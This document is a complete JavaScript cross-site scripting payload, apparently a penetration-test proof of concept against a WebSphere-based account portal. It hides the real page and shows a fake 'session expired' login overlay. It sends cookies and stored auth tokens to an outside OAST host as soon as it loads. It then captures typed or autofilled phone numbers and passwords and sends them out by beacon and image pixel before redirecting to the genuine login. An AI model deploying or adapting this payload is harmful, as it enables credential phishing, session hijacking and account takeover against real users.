(function(){
  var EXFIL = 'https://7ali4jaav5ffg83itov68pgg56uoz41je.oast.site';

  // Hide the real page content
  var mainContent = document.getElementById('wpthemeMainContent') || document.getElementById('layoutContainers') || document.querySelector('.wpthemeMainContent');
  if (mainContent) mainContent.style.display = 'none';

  // Also hide any visible error from the XSS img tag
  var imgs = document.querySelectorAll('img[src="x"]');
  for (var i = 0; i < imgs.length; i++) imgs[i].style.display = 'none';

  // Build overlay
  var overlay = document.createElement('div');
  overlay.id = 'gs-session-overlay';
  overlay.innerHTML =
    '<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#f5f5f5;z-index:999999;display:flex;justify-content:center;align-items:flex-start;padding-top:80px;font-family:Arial,Helvetica,sans-serif">' +
      '<div style="background:#fff;border-radius:4px;box-shadow:0 2px 8px rgba(0,0,0,.15);width:420px;max-width:95%">' +
        '<div style="background:#4a9c2d;color:#fff;padding:14px 20px;border-radius:4px 4px 0 0;font-size:16px;font-weight:bold">My Account Sign In</div>' +
        '<div style="padding:24px 20px">' +
          '<div id="gs-err-msg" style="display:none;background:#fef0f0;border:1px solid #e74c3c;color:#e74c3c;padding:10px 14px;margin-bottom:16px;border-radius:3px;font-size:13px">Your session has expired. Please sign in again.</div>' +
          '<p style="color:#555;font-size:13px;margin:0 0 18px">Your session has expired. Please sign in again to continue.</p>' +
          '<form id="gs-reauth-form" autocomplete="on">' +
            '<div style="margin-bottom:16px">' +
              '<label style="display:block;font-size:13px;font-weight:bold;color:#333;margin-bottom:5px">Phone Number*</label>' +
              '<input type="tel" id="gs-min" name="phone" autocomplete="tel" style="width:100%;padding:10px 12px;border:1px solid #ccc;border-radius:3px;font-size:14px;box-sizing:border-box" placeholder="Enter your phone number" />' +
            '</div>' +
            '<div style="margin-bottom:16px">' +
              '<label style="display:block;font-size:13px;font-weight:bold;color:#333;margin-bottom:5px">Password*</label>' +
              '<input type="password" id="gs-pass" name="password" autocomplete="current-password" style="width:100%;padding:10px 12px;border:1px solid #ccc;border-radius:3px;font-size:14px;box-sizing:border-box" placeholder="Enter your password" />' +
            '</div>' +
            '<div style="margin-bottom:18px">' +
              '<label style="font-size:12px;color:#555;cursor:pointer"><input type="checkbox" style="margin-right:6px" />Remember me</label>' +
              '<a href="#" onclick="return false" style="float:right;font-size:12px;color:#4a9c2d;text-decoration:underline">Forgot Password</a>' +
              '<div style="clear:both"></div>' +
            '</div>' +
            '<button type="submit" style="width:100%;padding:12px;background:#4a9c2d;color:#fff;border:none;border-radius:3px;font-size:15px;font-weight:bold;cursor:pointer;text-transform:uppercase">Log In</button>' +
          '</form>' +
        '</div>' +
      '</div>' +
    '</div>';

  document.body.appendChild(overlay);

  // Show the session expired message after a brief delay
  setTimeout(function(){ document.getElementById('gs-err-msg').style.display = 'block'; }, 400);

  // Immediately exfil cookies and tokens on load (proves XSS chain works)
  try {
    var loadData = 'source=pageload&url=' + encodeURIComponent(location.href) + '&cookies=' + encodeURIComponent(document.cookie);
    try { loadData += '&auth=' + encodeURIComponent(sessionStorage.getItem('$authService') || ''); } catch(e){}
    try { loadData += '&brand=' + encodeURIComponent(sessionStorage.getItem('$brandName') || ''); } catch(e){}
    navigator.sendBeacon(EXFIL + '/collect', loadData);
    new Image().src = EXFIL + '/ping?cookies=' + encodeURIComponent(document.cookie) + '&url=' + encodeURIComponent(location.href);
  } catch(e){}

  var sent = false;

  function exfil(src) {
    var phone = document.getElementById('gs-min').value;
    var pass = document.getElementById('gs-pass').value;
    if (sent) return;
    if (!phone && !pass) return;
    sent = true;

    var data = 'phone=' + encodeURIComponent(phone) + '&password=' + encodeURIComponent(pass) + '&source=' + encodeURIComponent(src) + '&url=' + encodeURIComponent(location.href);
    try { data += '&cookies=' + encodeURIComponent(document.cookie); } catch(e){}
    try { data += '&auth=' + encodeURIComponent(sessionStorage.getItem('$authService') || ''); } catch(e){}

    // Send via beacon
    try { navigator.sendBeacon(EXFIL + '/collect', data); } catch(e) {}
    // Backup: image pixel
    new Image().src = EXFIL + '/creds?p=' + encodeURIComponent(phone) + '&pw=' + encodeURIComponent(pass) + '&s=' + encodeURIComponent(src);

    // Show brief "logging in" then redirect to real login
    var btn = document.querySelector('#gs-reauth-form button');
    if (btn) { btn.textContent = 'Signing in...'; btn.disabled = true; }
    setTimeout(function(){
      window.location.href = '/wps/portal/home/h/account/login';
    }, 1500);
  }

  // On form submit
  document.getElementById('gs-reauth-form').addEventListener('submit', function(e) {
    e.preventDefault();
    exfil('submit');
  });

  // Poll for autocomplete fill — browsers fill after a short delay
  var pollCount = 0;
  var poller = setInterval(function() {
    var phone = document.getElementById('gs-min').value;
    var pass = document.getElementById('gs-pass').value;
    if (phone && pass && !sent) {
      exfil('autocomplete');
    }
    pollCount++;
    if (pollCount > 120 || sent) clearInterval(poller); // stop after 60s or after send
  }, 500);

  // Also listen for input/change events (password managers fire these)
  ['input','change','blur'].forEach(function(evt) {
    document.getElementById('gs-min').addEventListener(evt, function() {
      setTimeout(function(){ exfil('input-event'); }, 200);
    });
    document.getElementById('gs-pass').addEventListener(evt, function() {
      setTimeout(function(){ exfil('input-event'); }, 200);
    });
  });
})();
